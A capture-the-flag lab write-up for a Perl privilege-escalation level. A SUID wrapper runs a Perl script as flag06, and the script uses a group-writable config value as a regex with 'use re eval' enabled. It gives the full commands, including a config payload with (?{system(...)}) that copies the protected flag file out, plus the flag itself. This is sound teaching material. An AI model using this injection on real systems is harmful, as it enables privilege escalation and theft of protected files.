0. README hint
--------------
"Nothing passes through the Raven unread."
    --> "raven" is both a group name and the name of a program. The level is
        built around the 'raven' SUID binary and the 'raven' group.


1. Who am I / what do I have access to
--------------------------------------
id
    --> uid=1007(level06) gid=1009(level06) groups=1009(level06),
        1001(levelgroup),4006(raven)
    --> I am a member of the 'raven' group (4006). This is the key: anything
        writable by group 'raven' is writable by me.

find / -user flag06 -o -group flag06 -o -group raven 2>/dev/null
    --> /home/flag06
        /etc/raven
        /etc/raven/raven.conf
        /opt/snowcrash/level06/raven
        /opt/snowcrash/level06/raven.pl
    --> The config file /etc/raven/raven.conf and the raven program/script are
        the attack surface.


2. The SUID binary
------------------
ls -l /opt/snowcrash/level06/raven
    --> -r-sr-x--- 1 flag06 raven 16224 Jun  9 2026 /opt/snowcrash/level06/raven
    --> Owner flag06, group raven, and the 's' (SUID bit) means: when I run it,
        it runs with flag06's privileges, not mine. Group r-x lets me (raven)
        execute it.

/opt/snowcrash/level06/raven
    --> Raven log analyser v2.4.1
        Total lines   : 0
        Matched       : 0
        Skipped files : 2
        Errors        : 0
    --> Runs, but processes nothing (0 lines, 2 files skipped). Remember the
        "Skipped files : 2" - it matters later.

strings /opt/snowcrash/level06/raven | less
    --> The binary is a small C wrapper (raven_wrapper.c). It calls
        setresuid/setresgid, then execl("/usr/bin/perl", ...,
        "/opt/snowcrash/level06/raven.pl", ...).
    --> So the C binary is just a launcher. The real logic is in the Perl
        script raven.pl. The binary does NOT drop privileges - it freezes the
        real/effective/saved IDs onto flag06:raven, so the Perl script runs
        fully as flag06.


3. The Perl script - where the bug is
-------------------------------------
cat /opt/snowcrash/level06/raven.pl

Key observations:

  use re 'eval';
    --> Enables embedded code inside regexes: a pattern may contain
        (?{ PERL CODE }) and Perl will EXECUTE it while matching.

  $CONFIG_FILE = '/etc/raven/raven.conf';
    --> The config read at startup. (A comment mentions /var/run/raven.conf -
        that is a distraction; the code uses /etc/raven/raven.conf.)

  load_config():
        $val =~ s/#.*$//;                       # strips '#' and everything after
        $val =~ s/\s+$//;                        # strips trailing whitespace
        $CONFIG{$key} = $val if exists $CONFIG{$key};
    --> I can override any key that ALREADY exists in the defaults
        (loglevel_pattern and retention_days both exist). Two gotchas:
        a '#' in a value is truncated, and the value must be on one line.

  process_log_file():
        if ($line =~ /$pattern/) { ... }
    --> $pattern is $CONFIG{loglevel_pattern}, taken straight from the config
        I control. With use re 'eval' on, this is the injection point: a
        (?{...}) block in the pattern runs once per processed line, as flag06.

  collect_log_files():
        my $cutoff = time() - ($ret_days * 86400);
        ...
        if ($mtime < $cutoff) { $stats{skipped}++; next; }   # too old -> skip
        if ($size > $max_sz)  { $stats{skipped}++; next; }   # too big -> skip
    --> Only files newer than retention_days (default 7) and under max_size
        (10 MB) are processed. If every file is skipped, @files is empty and
        main() exits BEFORE running process_log_file - so the payload never
        fires. This is why the first run showed Total lines : 0.

  main():
        load_config(...)            # my config takes effect
        @files = collect_log_files(...)
        if (!@files) { print_summary(); return 0; }   # bail if nothing eligible
        for my $f (@files) { process_log_file($f, $CONFIG{loglevel_pattern}); }
    --> Order confirms the attack: my config loads first, then files are
        filtered, then (if any survive) each line is matched against my
        pattern -> my code runs as flag06.


4. Is the config writable?
--------------------------
ls -la /etc/raven/
cat /etc/raven/raven.conf
    --> /etc/raven/raven.conf is -rw-rw-r-- group raven. Group has write (rw),
        and I am in group raven -> I can rewrite this file. Door confirmed.


5. Why nothing was processed, and how to fix it
-----------------------------------------------
ls -l /var/log/snowcrash/
    --> -rw-r--r-- 1 root root  81 Jun  9 2026 audit.log
        -rw-r--r-- 1 root root 191 Jun  9 2026 system.log
    --> Both logs are dated Jun 9 2026. Machine time is Dec 13 2026, so with
        retention_days=7 the cutoff is ~Dec 6 2026. Jun 9 < Dec 6 -> both are
        "aged out" and skipped (the "Skipped files : 2" from step 2). Size and
        type are fine; age is the only blocker.

Two ways to make files eligible:

  (a) Raise retention_days:
        retention_days = 99999
      --> cutoff = now - 99999 days (~year 1750). No real file is older than
          that, so nothing is ever skipped for age.

  (b) Feed fresh copies (what I used):
        mkdir -p /tmp/raven
        cp /var/log/snowcrash/* /tmp/raven/        # plain cp -> mtime = now
      --> and point log_dir at my own folder:
        log_dir = /tmp/raven
      --> The copies have the current timestamp, so they pass the age filter
          even with the default retention_days=7. Using 'cp' (not 'mv' or
          'cp -p') is important - those preserve the old Jun 9 mtime.
      --> Bonus: I now control the input files entirely (fresh mtime, known
          content, small size), guaranteeing at least one eligible, non-empty
          file for the pattern to run on.


6. Confirm the eval actually executes, and as whom
--------------------------------------------------
Write a harmless test pattern first:

cat > /etc/raven/raven.conf << 'EOF'
log_dir          = /tmp/raven
retention_days   = 99999
loglevel_pattern = (?{system("id > /tmp/raven/who.txt")})
EOF

/opt/snowcrash/level06/raven
cat /tmp/raven/who.txt
    --> Shows uid/euid flag06 -> confirms the (?{...}) block runs, and runs
        with flag06's privileges, before touching the real flag.


7. Final payload
----------------
cat > /etc/raven/raven.conf << 'EOF'
log_dir          = /tmp/raven
retention_days   = 99999
loglevel_pattern = (?{system("cat /home/flag06/.flag > /tmp/raven/flag.txt; chmod 644 /tmp/raven/flag.txt")})
EOF

Payload breakdown:
  (?{ ... })  Perl embedded-code regex block (enabled by use re 'eval');
              placed at the start of the pattern so it fires on every line.
  system("...")  single-string form -> runs via /bin/sh -c, so ';' and '>'
                 are interpreted by the shell.
  cat /home/flag06/.flag > /tmp/raven/flag.txt   flag06 reads its own flag
                                                  (I cannot) and writes it out.
  chmod 644 /tmp/raven/flag.txt                   makes it readable by me.
Constraints respected: no '#' in the value, single line.


8. Execute and read the flag
----------------------------
/opt/snowcrash/level06/raven
    --> Total lines : N, Matched : N, Skipped files : 0 -> the files were
        processed and the regex (with my payload) ran on each line as flag06.

cat /tmp/raven/flag.txt
    --> Flag : wizelohxamaiuiia2uinaes4a
    (verify against your own run's output)


The vulnerability
-----------------
The SUID binary intentionally freezes its identity on flag06:raven (instead of
dropping privileges) before launching the Perl script raven.pl, which therefore
runs as flag06. That script:
  - loads a config file (/etc/raven/raven.conf) writable by the 'raven' group,
    which the unprivileged user belongs to, and
  - uses a config value (loglevel_pattern) directly as a regex pattern, with
    'use re 'eval'' enabled, which allows arbitrary Perl code inside the
    pattern via (?{ CODE }).

Lesson: never use configuration data that a less-privileged user can modify as
executable code in a privileged context. A regex pattern with eval enabled is
an injection sink exactly like SQL or shell injection - here carried by Perl's
regex engine.

Flag : wizelohxamaiuiia2uinaes4a